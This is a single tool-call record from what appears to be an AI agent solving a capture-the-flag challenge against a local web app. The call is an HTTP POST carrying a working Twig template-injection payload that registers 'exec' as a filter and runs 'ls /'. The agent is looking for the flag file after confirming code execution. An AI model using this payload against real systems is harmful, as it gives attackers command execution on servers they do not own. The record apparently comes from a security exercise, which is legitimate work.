# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if response contains directory listing from ls / revealing flag file location; RCE confirmed working (template executed) but cat /flag returned empty so need to locate actual flag path","directly_call_identifier":"twig_rce_ls_root","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('ls /')}}","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

